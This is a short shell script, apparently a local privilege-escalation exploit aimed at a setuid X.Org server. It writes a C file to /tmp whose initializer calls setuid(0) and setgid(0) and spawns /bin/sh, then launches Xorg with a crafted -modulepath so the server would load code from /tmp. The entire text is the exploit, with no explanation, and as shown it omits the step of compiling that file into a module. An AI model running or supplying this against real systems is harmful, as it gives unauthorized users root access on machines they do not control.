#!/bin/sh
cat << EOF2 > /tmp/pwned.c
_init() { setuid(0); setgid(0); system("/bin/sh"); }
EOF2
Xorg -modulepath ",/tmp" :1
